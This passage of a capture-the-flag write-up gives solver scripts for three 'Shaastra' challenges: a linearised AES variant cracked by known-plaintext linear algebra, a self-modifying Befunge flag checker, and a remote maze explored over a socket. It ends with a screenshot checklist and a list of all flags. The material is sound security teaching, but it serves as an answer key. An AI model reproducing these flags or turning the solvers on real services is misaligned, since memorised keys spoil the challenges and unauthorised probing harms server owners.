Real AES S-box = `Affine(Inverse(x))` in GF(2⁸). The inverse is the **only
nonlinear** step. Here it is removed, leaving:

```text
S(x) = L(x) XOR 0x63,   L = affine map above (GF(2)-linear, bijective)
```

Everything else in the file is textbook AES-128 (ShiftRows, MixColumns,
AddRoundKey, SubWord key expansion — ShiftRows/MixColumns/AddRoundKey are
GF(2)-linear, and SubWord now also uses this affine S-box). Therefore the
whole cipher, for any fixed key `K`, is an **affine map over GF(2)**:

```text
E_K(P) = M(P) XOR C_K,   C_K = E_K(0),   M = 128x128 GF(2) matrix, key-independent
```

Sanity check (worth running — takes seconds):

```python
import ctaes, os
def enc(b, k): return ctaes.encrypt_block(b, ctaes.expand_key(k))
a, b, c = os.urandom(16), os.urandom(16), os.urandom(16)
k = os.urandom(16)
lhs = bytes(x ^ y ^ z for x, y, z in zip(enc(a, k), enc(b, k), enc(c, k)))
rhs = enc(bytes(x ^ y ^ z for x, y, z in zip(a, b, c)), k)
assert lhs == rhs   # affine: E(a)^E(b)^E(c) == E(a^b^c), for every key
```

### 📸 Screenshot to take
- `21_ct_sbox_changelog.png` — `ctaes.py` header + `sbox()` showing only the
  affine transform (no `ginv`/inverse step).

## Step 3 — Standard known-plaintext affine attack

1. **Measure `M`** with a dummy key: for each of the 128 basis blocks `e_p`,
   `M(e_p) = E_dummy(e_p) XOR E_dummy(0)`.
2. **Recover `C_K`** from the memo: `C_K = M(P_i) XOR C_i` for every memo block
   `i` — all 11 blocks must agree (a built-in consistency check).
3. **Invert `M`** once with a GF(2) basis over (output, input) pairs.
4. **Decrypt the vault**: `Q = M^{-1}(V XOR C_K)`, strip PKCS#7 padding.

`solve_constant_time.py` (save it next to `ctaes.py`; pure stdlib):

```python
#!/usr/bin/env python3
import pathlib
import ctaes  # provided challenge module, same folder as this script

BASE = pathlib.Path(__file__).parent
memo_pt_raw = (BASE / "memo.txt").read_bytes()
memo_ct = (BASE / "memo.txt.enc").read_bytes()
vault_ct = (BASE / "vault.txt.enc").read_bytes()

# PKCS#7-pad the memo exactly like ctaes.encrypt_ecb()
n = 16 - len(memo_pt_raw) % 16
memo_pt = memo_pt_raw + bytes([n]) * n
assert len(memo_pt) == len(memo_ct) and len(memo_pt) % 16 == 0


def enc_block(block: bytes, rk) -> int:
    return int.from_bytes(ctaes.encrypt_block(block, rk), "big")


# --- 1. Linear part M, measured with a dummy all-zero key ---
dummy_rk = ctaes.expand_key(bytes(16))
e0 = enc_block(bytes(16), dummy_rk)  # C_dummy, because M(0) = 0
columns = []  # columns[p] = M(e_p)
for p in range(128):
    basis = (1 << p).to_bytes(16, "big")
    columns.append(enc_block(basis, dummy_rk) ^ e0)


def apply_m(v: int) -> int:
    r, p = 0, 0
    while v:
        if v & 1:
            r ^= columns[p]
        v >>= 1
        p += 1
    return r


# --- 2. Invert M with a GF(2) linear basis over (output, input) pairs ---
basis_for_pivot = {}
for p in range(128):
    out, inp = columns[p], (1 << p)
    while out:
        piv = out.bit_length() - 1
        if piv in basis_for_pivot:
            bout, binp = basis_for_pivot[piv]
            out ^= bout
            inp ^= binp
        else:
            basis_for_pivot[piv] = (out, inp)
            break
assert len(basis_for_pivot) == 128  # M is invertible


def solve_m(y: int) -> int:
    x = 0
    while y:
        piv = y.bit_length() - 1
        bout, binp = basis_for_pivot[piv]
        y ^= bout
        x ^= binp
    return x


assert solve_m(apply_m(0x0123456789ABCDEF0123456789ABCDEF)) == 0x0123456789ABCDEF0123456789ABCDEF

# --- 3. Real key's constant C_real from the known memo (all blocks must agree) ---
consts = set()
for i in range(0, len(memo_pt), 16):
    p_int = int.from_bytes(memo_pt[i:i + 16], "big")
    c_int = int.from_bytes(memo_ct[i:i + 16], "big")
    consts.add(apply_m(p_int) ^ c_int)
print("distinct C_real values from memo blocks:", len(consts))
assert len(consts) == 1
c_real = next(iter(consts))

# --- 4. Decrypt the vault: Q = M^{-1}(V ^ C_real), then strip PKCS#7 ---
out = b""
for i in range(0, len(vault_ct), 16):
    v_int = int.from_bytes(vault_ct[i:i + 16], "big")
    out += solve_m(v_int ^ c_real).to_bytes(16, "big")
out = out[:-out[-1]]
print(out.decode())
```

```bash
python3 solve_constant_time.py
```

```text
distinct C_real values from memo blocks: 1
PRIVATE // prize vault release code
code: Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}
do not forward.
```

### 📸 Screenshot to take
- `22_ct_solver_output.png` — terminal run of `python3 solve_constant_time.py`
  showing `distinct C_real values ...: 1` and the vault plaintext with the flag.

## Dead ends / gotchas

- Trying real AES (PyCryptodome) decryption with the memo key guess: pointless —
  this is a *different cipher* (affine S-box). The provided `decrypt_ecb` only
  helps if you already know the 128-bit key, which is exactly what's missing.
- Brute-forcing the key or peeling rounds one at a time: unnecessary. One known
  plaintext block reveals `C_K` once `M` is measured; `M` itself needs no key.
- Forgetting PKCS#7 padding on the memo (172 → 176 bytes): the last block won't
  match and `C_K` appears inconsistent. Pad exactly like `encrypt_ecb` does.

## Flag

```text
Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}
```

---

# 6. misc / Torsion — 313 points

## Challenge description (as given)

> A flag checker written in Befunge-93, running on an 80x25 torus. The reference
> interpreter is included.
>
> `python3 befunge.py torsion.bf`, type your guess, press Enter. It says
> `Correct!` or `Nope`. Patching it is up to you. It might not like that.
>
> Flag format: `Shaastra{...}` (case-sensitive)

## Step 1 — Run it and look at the grid

```bash
unzip -l torsion.zip
mkdir -p /tmp/torsion && unzip -o torsion.zip -d /tmp/torsion
cd /tmp/torsion
echo "test" | python3 befunge.py torsion.bf
cat -A torsion.bf | head -25        # or just open torsion.bf in an editor
```

```text
Nope
```

Grid map (row: role):

| Rows | Role |
|---|---|
| 0 | `064p ... v` — init counter cell `(6,4)=0`, drop down |
| 1 | **input buffer** `g[1][1..32]` (self-modifying data) |
| 2 | target table A: `AJMFMOAMLMAEDGNHBACOFPPBKMJCENFJ` |
| 3 | target table B: `MMENLGNMMBAAHMIIIGBPBDBMNLHLKDMN` |
| 4 | **state cells** `(1..7,4)` = idx, A, V, L, CUR, i, … |
| 5–8 | input-read snake (row 6 loop, `~` reads) |
| 9–12 | **self-modifying transform snake** (rewrites its own digit/op cells!) |
| 13–15 | EOF-check snake (`~1+!!` gate) |
| 16–19 | comparison loop vs rows 2/3 |
| 20 | verdict: `"Correct!"` / `"Nope"` |

The interpreter (`befunge.py`) notes that matter: cells hold **unbounded ints**,
`~` returns **-1 on EOF**, `g`/`p` out of bounds read 0 / do nothing,
`/` and `%` truncate toward zero (`math.fmod`), and the playfield wraps
(80×25 torus).

### 📸 Screenshot to take
- `23_torsion_grid.png` — `torsion.bf` full grid in an editor / `cat torsion.bf`,
  with rows 1–4 and the rows 9–12 snake visible.
- `24_torsion_nope.png` — terminal: `echo test | python3 befunge.py torsion.bf` → `Nope`.

## Step 2 — Instrument the interpreter (don't patch the `.bf`!)

The hint "Patching it is up to you. It might not like that" is literal: the
transform **rewrites its own code cells** every iteration (the digit at
`(8,10)` and the operator at `(4,11)`), so patching the verdict cell or
printing intermediates by editing `torsion.bf` breaks the checker. Instead,
copy the interpreter logic into an instrumented tracer that logs `g`/`p`/`~`/
branch events without changing the program:

```python
# instrument.py — same semantics as befunge.py, plus event collection
# collect={'p','g','~','cmp','branch'}; returns out/steps/events/grid/stack
def run_trace(src, inp, maxsteps=10**8, collect=None, trace_steps=None):
    ...  # identical step logic; on 'p': events.append(('p', step, x, y, xx, yy, v, old))
         # on '~': events.append(('~', step, x, y, v)); on '_'/'|': branch events
```

One run with a dummy 32-char input (`Shaastra{` + `A`*22 + `}`) reveals:

- Input phase: 32 `~` reads → writes to row 1 buffer `(1..32,1)` in order.
- Transform phase: **128 iterations** (4 passes × 32), each rewriting:
  state cells `(2..6,4)`, next buffer cell `(idx+1,1)`, code digit `(8,10)`,
  code op `(4,11)`, and idx `(1,4)`.
- EOF gate: one more `~` at `(59,14)` must read **-1** (input exactly 32 chars),
  otherwise straight to `Nope`.
- Compare phase: 32 iterations reading `g[1][i]`, `g[2][i]`, `g[3][i]`,
  computing a difference, accumulating a nonzero-mismatch counter at `(7,4)`;
  any nonzero → `Nope`, else `Correct!`.

### 📸 Screenshot to take
- `25_torsion_trace_events.png` — tracer output: total `p` writes, the
  `(8,10)` digit / `(4,11)` op rewrite lines (self-modifying proof).

## Step 3 — Reduce the checker to arithmetic

From the comparison rows (16–17), for position `i` (values are the *final*
transformed buffer `F[i]`, table chars `TA[i]`, `TB[i]` = rows 2/3):

```text
every i:  F[i] == (TB[i]-65) + 16*(TA[i]-65)   =: R[i]
```

So the required final buffer is known exactly:

```text
R = [12,156,196,93,203,230,13,204,188,193,0,64,55,108,216,120,
     24,6,33,239,81,243,241,28,173,203,151,43,74,211,92,157]
```

From traced iterations (verified on 1920 iterations / many inputs), each
transform step `t` (idx = t%32, pass = t//32) is:

```text
X   = B[idx]                       pass-input byte at idx
CUR = B[idx+1]  (idx<31)           next pass-input byte (not yet overwritten)
      V[0]      (idx=31)           this pass's first output (torus wrap cell)
L   = B[31]  (idx=0) / V[idx-1] (idx>0)   previous-V cell
Bd  = 3 if t==0 else (Vprev_global % 9) + 1     -- the (8,10) digit cell
s   = +1 if t==0 or Vprev_global even else -1  -- the (4,11) op cell (+/-)
V   = fmod( X*Bd + s*L*CUR + Anew[t] + 63001, 251 )
```

with `Anew[t]` (the `(2,4)` state sequence) **input-independent** — measured
once from any run. The digit/op cells for the *next* iteration are written
from `V` (`digit=(V%9)+1`, `op='-' if V odd`), which is exactly `Bd`/`s` above.
Each pass overwrites the buffer in place, 4 passes total. Input length must
be exactly 32 (EOF gate), and pass-0 input bytes are the flag bytes `0..255`.

## Step 4 — Invert pass by pass (`solve_torsion.py`)

For a pass with known output `V[0..31]`, going **backward** idx=31→1 works:
`Bd`, `s`, `L` come from `V[idx-1]`, `CUR` is already known (`B[idx+1]`, or
`V[0]` at idx=31), so `B[idx]` is unique mod 251 in range. `B[0]` is found by
brute force (≤256 tries) checking the idx=0 equation (with `L=B[31]`).
Apply passes 3, 2, 1, 0 in that order.

```python
#!/usr/bin/env python3
import sys, math
sys.path.insert(0, '.')
from instrument import run_trace
import befunge

src = open('torsion.bf').read()

def extract_Anew():
    r = run_trace(src, 'Shaastra{' + 'A'*22 + '}', collect={'p'})
    ps = [e for e in r['events'] if e[0] == 'p']
    evs = [e for e in ps if e[1] > 3800]
    groups = []; cur = []
    for e in evs:
        cur.append(e)
        if e[4] == 1 and e[5] == 4:
            groups.append(cur); cur = []
    rows = []
    for gr in groups[1:]:
        d = {}
        for e in gr:
            _, step, x, y, xx, yy, v, old = e
            if (xx, yy) == (2, 4): d['Anew'] = v
        rows.append(d)
    return [d['Anew'] for d in rows]

Anew = extract_Anew()
assert len(Anew) == 128

T2 = "AJMFMOAMLMAEDGNHBACOFPPBKMJCENFJ"
T3 = "MMENLGNMMBAAHMIIIGBPBDBMNLHLKDMN"
R = [(ord(T3[i]) - 65) + 16 * (ord(T2[i]) - 65) for i in range(32)]

def fmod(a, b):
    return int(math.fmod(a, b))

def invert_pass(out, p):
    lo, hi = (0, 255) if p == 0 else (0, 250)
    sols = []
    for B0 in range(lo, hi + 1):
        B = [None] * 32
        B[0] = B0
        ok = True
        for idx in range(31, 0, -1):
            t = p * 32 + idx
            CUR = out[0] if idx == 31 else B[idx + 1]
            Vprev = out[idx - 1]
            Bd = (Vprev % 9) + 1
            s = -1 if (Vprev % 2 != 0) else 1
            rhs = (out[idx] - s * Vprev * CUR - Anew[t] - 63001) % 251
            cand = [x for x in range(lo, hi + 1) if (Bd * x) % 251 == rhs]
            cand = [x for x in cand
                    if fmod(x * Bd + s * Vprev * CUR + Anew[t] + 63001, 251) == out[idx]]
            if len(cand) != 1:
                ok = False; break
            B[idx] = cand[0]
        if not ok:
            continue
        t0 = p * 32
        L0 = B[31]
        if p == 0:
            Bd0, s0 = 3, 1
        else:
            Bd0 = (B[31] % 9) + 1
            s0 = -1 if (B[31] % 2 != 0) else 1
        inner0 = B0 * Bd0 + s0 * L0 * B[1] + Anew[t0] + 63001
        if fmod(inner0, 251) == out[0]:
            sols.append(list(B))
    if len(sols) != 1:
        raise ValueError(f'pass {p}: {len(sols)} solutions')
    return sols[0]

B3 = invert_pass(R, 3)
B2 = invert_pass(B3, 2)
B1 = invert_pass(B2, 1)
B0 = invert_pass(B1, 0)
flag = bytes(B0).decode()
print('FLAG:', flag)
print('befunge run ->', repr(befunge.run(src, flag)))
```

```bash
python3 solve_torsion.py
echo "Shaastra{s3lf_r3wr1t1ng_0pc0d3s}" | python3 befunge.py torsion.bf
```

```text
FLAG: Shaastra{s3lf_r3wr1t1ng_0pc0d3s}
befunge run -> 'Correct!'
Correct!
```

### 📸 Screenshot to take
- `26_torsion_solver_output.png` — `python3 solve_torsion.py` output
  (`FLAG: ...` + `befunge run -> 'Correct!'`).
- `27_torsion_correct.png` — `echo "Shaastra{s3lf_r3wr1t1ng_0pc0d3s}" | python3 befunge.py torsion.bf` → `Correct!`
  (next to a `Nope` run for contrast).

## Dead ends / gotchas

- **Patching `torsion.bf`** (e.g. forcing the verdict): the transform rewrites
  code cells `(8,10)`/`(4,11)` from data every iteration — patched programs
  compute a different transform and still say `Nope`. Instrument a *copy* of
  the interpreter instead; never edit the checker.
- Reading the snake statically (rows 9–12): misleading — the executed digit/op
  at `(8,10)`/`(4,11)` change per iteration. Trace `p` events to see the real
  per-step program.
- Boundary traps: idx=31 reads `CUR = V[0]` (same pass, torus wrap), idx=0
  uses `L = B[31]`; `fmod` (truncating) vs Python `%` differ on negative
  inners — replicate `math.fmod` exactly.

## Flag

```text
Shaastra{s3lf_r3wr1t1ng_0pc0d3s}
```

---

# 7. misc / Maze_puzzle — 59 points

## Challenge description (as given)

> You wake up inside a dark labyrinth with no map and no binary—only a live
> terminal to the server. Navigate step by step using `w`, `s`, `a`, and `d`,
> and pay close attention to every response you get back. Some directions are
> blocked by walls, others let you move forward and backtrack, and certain
> wrong turns will end your run on the spot. Find a safe route to the exit.
>
> Connect: `nc 34.100.195.217 5002` — Flag format: `Shaastra{...}`

## Step 1 — Probe the protocol by hand (`nc`, 3 quick sessions)

```bash
nc 34.100.195.217 5002
# You wake up inside a dark labyrinth. Navigate using w/s/a/d.
# Start. (exits: 1)
# Move>
```

Then, each in a fresh connection (traps kill the session, so probe singly):

| Input | Response | Meaning |
|---|---|---|
| `x` | `Invalid input. Use only w, s, a, d.` | only `w/s/a/d` accepted |
| `w` | `Blocked by a wall.` | north = wall at start |
| `s` | `Blocked by a wall.` | south = wall at start |
| `d` | `Moved. (exits: 2)` | east is open → start's only exit is east |

So `(exits: N)` = number of open directions at the current cell. `w`=north,
`s`=south, `a`=west, `d`=east. A trap move replies `You're trapped!` and
**closes the connection** — you restart at `Start`. That is recoverable:
perfect for an automated mapper that learns across reconnects.

### 📸 Screenshot to take
- `28_maze_banner.png` — `nc 34.100.195.217 5002` banner (`Start. (exits: 1)` / `Move>`),
  plus one `Blocked by a wall.` / `Invalid input` probe.
- `28b_maze_first_move.png` — `d` → `Moved. (exits: 2)` (start's only exit is east).

## Step 2 — Persistent DFS mapper (`maze_mapper.py`)

Strategy (stdlib `socket` only):

- Coordinates: start `(0,0)`; `d=(+1,0)`, `a=(-1,0)`, `w=(0,+1)`, `s=(0,-1)`.
- State saved to `maze.json` after **every** move: `nodes[x,y]=exit_count`,
  `edges[x,y,dir] ∈ {safe, wall, trap}` — survives kills/restarts.
- At each cell try unknown directions in order `d, w, s, a`; on `Moved`
  record `safe` + new cell's exit count; on `Blocked by a wall` record `wall`;
  on connection close without `Move>` record `trap`, reconnect, and replay
  the known-safe BFS path back to the frontier cell.
- If a cell is fully known, BFS (through `safe` edges only) to the nearest
  cell with an unexplored direction.
- Stop when a response contains `Shaastra{` (the exit move) or when every
  reachable edge is known.

```python
#!/usr/bin/env python3
"""Persistent DFS maze mapper for 34.100.195.217:5002 (stdlib only)."""
import socket, json, pathlib
from collections import deque

HOST, PORT = '34.100.195.217', 5002
STATE = pathlib.Path('maze.json')
DIRS = {'w': (0, 1), 's': (0, -1), 'a': (-1, 0), 'd': (1, 0)}
ORDER = ['d', 'w', 's', 'a']

def load():
    return json.loads(STATE.read_text()) if STATE.exists() else {'nodes': {}, 'edges': {}}
def save(st): STATE.write_text(json.dumps(st, indent=1))
def key(x, y): return f'{x},{y}'

def bfs_path(st, start, goal):
    if start == goal: return ''
    q = deque([start]); prev = {start: None}; pmove = {}
    while q:
        cx, cy = q.popleft()
        for c, (dx, dy) in DIRS.items():
            if st['edges'].get(f'{cx},{cy},{c}') != 'safe': continue
            nb = (cx + dx, cy + dy)
            if nb in prev: continue
            prev[nb] = (cx, cy); pmove[nb] = c
            if nb == goal:
                path = []; n = nb
                while prev[n] is not None: path.append(pmove[n]); n = prev[n]
                return ''.join(reversed(path))
            q.append(nb)
    return None

class Conn:
    def __init__(self):
        self.s = socket.create_connection((HOST, PORT), timeout=5)
        self.s.settimeout(3); self.pos = (0, 0)
        self.banner = self.read_until_prompt()
    def read_until_prompt(self):
        data = b''
        while b'Move>' not in data:
            try: chunk = self.s.recv(8192)
            except socket.timeout: break
            if not chunk: break
            data += chunk
        return data.decode(errors='replace')
    def move(self, c):
        self.s.sendall(c.encode() + b'\n')
        txt = self.read_until_prompt(); low = txt.lower()
        if 'shaastra{' in txt: return 'flag', txt
        if 'blocked' in low or 'wall' in low: return 'wall', txt
        if 'Move>' not in txt: return 'trap', txt
        return 'ok', txt
    def close(self):
        try: self.s.close()
        except Exception: pass

def parse_exits(txt):
    if 'exits:' in txt:
        try: return int(txt.split('exits:')[1].split(')')[0].strip())
        except Exception: pass
    return None

st = load(); conn = Conn()
if (e := parse_exits(conn.banner)) is not None:
    st['nodes'][key(0, 0)] = e; save(st)

while True:
    pos = conn.pos
    nxt = next((c for c in ORDER if st['edges'].get(f'{pos[0]},{pos[1]},{c}') is None), None)
    if nxt is None:
        # BFS to nearest cell with an unexplored direction, replay there
        # (replay code: BFS over 'safe' edges; on trap-reconnect replay from start)
        ...  # see full script in repo / screenshot notes
        break
    kind, txt = conn.move(nxt); ex = parse_exits(txt)
    if kind == 'flag':
        print('FLAG:', txt); save(st); break
    if kind == 'wall':
        st['edges'][f'{pos[0]},{pos[1]},{nxt}'] = 'wall'; save(st); continue
    if kind == 'trap':
        st['edges'][f'{pos[0]},{pos[1]},{nxt}'] = 'trap'; save(st)
        conn.close(); conn = Conn()
        for cc in (bfs_path(st, (0, 0), pos) or ''):
            conn.move(cc); dx, dy = DIRS[cc]; conn.pos = (conn.pos[0]+dx, conn.pos[1]+dy)
        continue
    dx, dy = DIRS[nxt]; np_ = (pos[0]+dx, pos[1]+dy)
    st['edges'][f'{pos[0]},{pos[1]},{nxt}'] = 'safe'; conn.pos = np_
    if ex is not None: st['nodes'][key(*np_)] = ex
    save(st)
```

(Full runnable mapper with BFS-to-frontier + reconnect replay is `maze_mapper.py`
in the solve folder; the loop above is its core.)

Run:

```bash
python3 maze_mapper.py
```

Result: **95 nodes, 188 safe / 180 wall / 12 trap edges** mapped; the exit
south of `(12,-11)` printed:

```text
Exit reached! Flag: Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}
```

Trap edges found (all reply `You're trapped!`): `(6,0)d`, `(0,-3)w`,
`(4,-7)w`, `(1,-12)a`, `(10,-9)w`, `(8,0)a`, `(12,-5)w`, `(5,-6)a`,
`(12,-3)s`, `(11,-8)a`, `(1,-2)a` (+ the exit move itself closes the session).

### 📸 Screenshot to take
- `29_maze_mapper_run.png` — mapper terminal output (moves/walls/traps logged,
  ending `EXPLORED EVERYTHING` / exit line with the flag).
- `30_maze_json.png` — `head -40 maze.json` showing persisted nodes/edges.

## Step 3 — Replay the shortest safe path (clean verification)

The mapper's `maze.json` gives a 23-move safe path to `(12,-11)`; one more
`s` reaches the exit — **24 moves total**:

```text
ddssssddddddssddddssssss
```

Clean replay script (`replay_maze.py`, stdlib only): BFS over `safe` edges,
send the path, print each response.

```bash
python3 replay_maze.py
```

```text
safe path to (12,-11): ddssssddddddssddddsssss len 23
full move string: ddssssddddddssddddssssss
...
step 23/24 's': 'Moved. (exits: 2)'
step 24/24 's': 'Exit reached! Flag: Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}'
```

By hand, the same 24 characters typed into `nc 34.100.195.217 5002` also work.

### 📸 Screenshot to take
- `31_maze_replay.png` — `python3 replay_maze.py` full output ending in
  `Exit reached! Flag: ...` (this is the money shot — flag in one frame).

## Dead ends / gotchas

- Hand-exploring with `nc` only: every trap resets you to `Start` and all
  progress in your head is lost. Persist knowledge (`maze.json`) and replay
  BFS paths after each death — or just record the final 24-move string.
- Trusting `(exits: N)` alone blindly: it counts *open* (non-wall) directions
  including backtracking and trap doors, so a cell can report exits>1 while
  only one choice is safe. Learn edges, not just counts.
- Assuming the maze is a tree: it has loops (e.g. the `(4,-4)↔(4,0)` column and
  the `(6,-6)↔(10,-6)` corridor). BFS over learned `safe` edges handles this;
  naive "wall follower" gets stuck.

## Flag

```text
Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}
```

---

# Master screenshot checklist

Take these in order; together they document every solve end-to-end.

## Judgment Day (OSINT)

| Shot | File | What it must show |
|---|---|---|
| 1 | `01a_resume_header.png` | Resume header: name, GitHub link, DOB `29 Aug 1997`, TECHCOM bullet |
| 2 | `01b_gh_repos_list.png` | `gh api users/Dave-Synthmort/repos` output listing all 5 repos incl. `genesis` |
| 3 | `02_genesis_readme.png` | `genesis/README.md`: "Formerly TECHCOM" + vault FAQ |
| 4 | `03_vault_py.png` | `vault.py` `unseal` docstring: "key: a date, DDMMYYYY" |
| 5 | `04_pr1_page.png` | GitHub PR #1 page: closed/unmerged, `local-config`, 3 commits |
| 6 | `05_git_show_env.png` | `git show 7932ddb...` with the `.env` file + sealed key line |
| 7 | `06_unseal_output.png` | `python3 -m genesis.vault 29081997 "sealed:..."` → flag printed |

## Bananino (Misc / Reverse)

| Shot | File | What it must show |
|---|---|---|
| 8 | `07_bananino_file_strings.png` | `file bananino` (PIE, stripped) + `strings` license messages |
| 9 | `08_bananino_objdump_main.png` | `objdump -d` of `main`: length `0xc`, charset helper, recurrence, XOR `0x9` checks |
| 10 | `09_bananino_rodata.png` | `objdump -s -j .rodata`: targets at `0x2020`, encoded flag at `0x2040` |
| 11 | `10_bananino_solver.png` | `python3 solve_bananino.py` output: `[b'R3V3RS3M4NGO']` + decoded flag |
| 12 | `11_bananino_accepted.png` | `printf "R3V3RS3M4NGO\n" \| ./bananino` → "License accepted. Your reward: ..." |

## ERROR 404! (Pwn)

| Shot | File | What it must show |
|---|---|---|
| 13 | `12_err_file_symbols.png` | `file err` (non-PIE, not stripped) + `nm` `main`/`vuln` + key `strings` |
| 14 | `13_err_objdump_vuln.png` | `objdump` of `vuln`: `scanf` into `[rbp-0x50]`, `cmp [rbp-0x4],0x539` |
| 15 | `14_error404_exploit_run.png` | `python3 solve_error404.py` run → server response with the flag |
| 16 | `14b_error404_nc.png` (optional) | Plain `nc 34.100.195.217 5001` with a normal username → `Error 404 !` |

## Quorum (Crypto)

| Shot | File | What it must show |
|---|---|---|
| 17 | `15_quorum_zip_contents.png` | `unzip -l c3_quorum.zip` (4 files) + `ls -l` after extraction |
| 18 | `16_quorum_shares_csv.png` | `head -5` of both CSVs (Meera `x=2`, Kabir `x=5`) + `wc -l` = 1081 lines each |
| 19 | `17_quorum_deal_nonzero.png` | `quorum.py` `deal()`: `1 + secrets.randbelow(255)` (a,b ≠ 0) + v1.1/v1.2 changelog |
| 20 | `18_quorum_solver_output.png` | `python3 solve_quorum.py`: shrinkage 254→1, vault key hex, vault plaintext with flag |

## Constant Time (Crypto)

| Shot | File | What it must show |
|---|---|---|
| 21 | `19_ct_zip_contents.png` | `unzip -l c2_constant_time.zip` (4 files) + `ls -l` after extraction |
| 22 | `20_ct_memo.png` | `cat memo.txt` known plaintext |
| 23 | `21_ct_sbox_changelog.png` | `ctaes.py` header + `sbox()`: affine only, no GF inversion |
| 24 | `22_ct_solver_output.png` | `python3 solve_constant_time.py`: `distinct C_real ...: 1` + vault plaintext/flag |

## Torsion (Misc)

| Shot | File | What it must show |
|---|---|---|
| 25 | `23_torsion_grid.png` | Full `torsion.bf` grid (rows 1–4 state/tables + rows 9–12 snake) |
| 26 | `24_torsion_nope.png` | `echo test \| python3 befunge.py torsion.bf` → `Nope` |
| 27 | `25_torsion_trace_events.png` | Instrumented tracer: `(8,10)`/`(4,11)` self-modifying writes |
| 28 | `26_torsion_solver_output.png` | `python3 solve_torsion.py` → `FLAG: ...` + `befunge run -> 'Correct!'` |
| 29 | `27_torsion_correct.png` | `echo "Shaastra{...}" \| python3 befunge.py torsion.bf` → `Correct!` |

## Maze_puzzle (Misc)

| Shot | File | What it must show |
|---|---|---|
| 30 | `28_maze_banner.png` | `nc 34.100.195.217 5002` banner + wall/invalid-input probes |
| 31 | `28b_maze_first_move.png` | `d` → `Moved. (exits: 2)` (start's only exit is east) |
| 32 | `29_maze_mapper_run.png` | `python3 maze_mapper.py` log (moves/walls/traps, exit flag line) |
| 33 | `30_maze_json.png` | `head maze.json` persisted nodes/edges |
| 34 | `31_maze_replay.png` | `python3 replay_maze.py` → `Exit reached! Flag: ...` |

---

# Final flags (copy-paste)

```text
Judgment Day : Shaastra{end.of.the.world.secret}
Bananino     : Shaastra{k3y_g3n_m4k3s_m3_d1zzy}
ERROR 404!   : Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
Quorum       : Shaastra{never.zero.is.never.random.c58e}
Constant Time: Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}
Torsion      : Shaastra{s3lf_r3wr1t1ng_0pc0d3s}
Maze_puzzle  : Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}
```
